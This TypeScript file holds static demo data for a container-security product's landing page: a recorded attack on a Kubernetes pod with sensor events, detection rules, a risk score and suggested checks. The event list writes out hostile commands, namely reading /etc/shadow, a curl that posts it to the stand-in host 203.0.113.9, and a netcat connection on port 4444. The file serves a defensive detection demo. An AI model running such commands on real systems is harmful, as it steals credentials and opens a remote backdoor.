// The landing page's demo (section 9, "02 / Demo"): STATIC data in the page, copied from the
// real kill-chain incident of the dev database (apps/web/tests/fixtures/kill-chain.json; a test
// keeps the two equal). The landing page never calls the API.
export const DEMO = {
  pod: "payments-7fbb7fc75c-kwwxv",
  namespace: "payments",
  first: "08:27:36",
  last: "08:27:51",
  seconds: 15,
  /** What the sensor saw, one line per event (process starts, a file read, connections). */
  events: [
    { time: '08:27:36', kind: 'proc', text: 'bash' },
    { time: '08:27:39', kind: 'proc', text: 'kubectl get pods -n payments' },
    { time: '08:27:42', kind: 'proc', text: 'kubectl auth can-i --list' },
    { time: '08:27:45', kind: 'file', text: 'cat /etc/shadow' },
    { time: '08:27:48', kind: 'proc', text: 'curl -s -X POST --data-binary @/etc/shadow http://203.0.113.9/x' },
    { time: '08:27:48', kind: 'net', text: 'curl -> 203.0.113.9:80' },
    { time: '08:27:51', kind: 'proc', text: 'nc 203.0.113.9 4444' },
    { time: '08:27:51', kind: 'net', text: 'nc -> 203.0.113.9:4444' },
  ],
  detections: [
  {
    "time": "08:27:36",
    "rule": "KS-RT-001",
    "name": "Shell started in a container",
    "stage": "execution",
    "score": 50
  },
  {
    "time": "08:27:39",
    "rule": "KS-RT-012",
    "name": "Container contacted the Kubernetes API",
    "stage": "discovery",
    "score": 50
  },
  {
    "time": "08:27:42",
    "rule": "KS-RT-012",
    "name": "Container contacted the Kubernetes API",
    "stage": "discovery",
    "score": 50
  },
  {
    "time": "08:27:45",
    "rule": "KS-RT-004",
    "name": "Sensitive credential file read",
    "stage": "credential_access",
    "score": 80
  },
  {
    "time": "08:27:48",
    "rule": "KS-RT-006",
    "name": "Connection to a public address",
    "stage": "command_and_control",
    "score": 30
  },
  {
    "time": "08:27:48",
    "rule": "KS-RT-002",
    "name": "Download or network tool run in a container",
    "stage": "command_and_control",
    "score": 55
  },
  {
    "time": "08:27:51",
    "rule": "KS-RT-002",
    "name": "Download or network tool run in a container",
    "stage": "command_and_control",
    "score": 55
  },
  {
    "time": "08:27:51",
    "rule": "KS-RT-007",
    "name": "Connection on a reverse-shell or backdoor port",
    "stage": "command_and_control",
    "score": 70
  },
  {
    "time": "08:27:51",
    "rule": "KS-RT-006",
    "name": "Connection to a public address",
    "stage": "command_and_control",
    "score": 30
  }
],
  score: 100,
  band: "critical",
  stages: ["execution", "credential_access", "discovery", "command_and_control"],
  factors: [
  {
    "key": "base",
    "points": 80,
    "label": "Highest detection: KS-RT-004 scored 80"
  },
  {
    "key": "stage_spread",
    "points": 24,
    "label": "Detections span 4 attack stages (3 beyond the first)"
  },
  {
    "key": "progression",
    "points": 10,
    "label": "Stages move forward through the attack order (2 forward moves)"
  },
  {
    "key": "repeat",
    "points": 6,
    "label": "Rules fired more than once (3 extra occurrences)"
  },
  {
    "key": "clamp",
    "points": -20,
    "label": "Capped at 100 (raw total 120)"
  }
],
  headline: "possible credential theft with outbound command-and-control traffic",
  summary: "Pod payments/payments-7fbb7fc75c-kwwxv (Deployment payments) produced 9 detections across 4 attack stages between 08:27:36 and 08:27:51 UTC on 2026-12-04 (15 s). Activity moved from execution through discovery and credential access to command and control, which is consistent with an attack in progress. Risk score 100 (critical): highest detection 80 and 3 further stages (+24). It follows an earlier incident on the same pod that ended 27 min 21 s before it began.",
  whatToCheck: [
  "Review the pod's recent logs and who is allowed to open a shell in it.",
  "Compare the processes in the tree with what the image is expected to run.",
  "Find out which credentials or tokens the pod can read and what they grant.",
  "Review the service account's permissions and recent API activity."
],
} as const;

/** The alert tags scattered in the hero frame: the commands of the same incident. */
export const HERO_TAGS = ['bash', 'kubectl get pods', 'kubectl auth can-i', 'cat /etc/shadow', 'curl -> 203.0.113.9', ':80 public address', 'nc -> :4444'] as const;
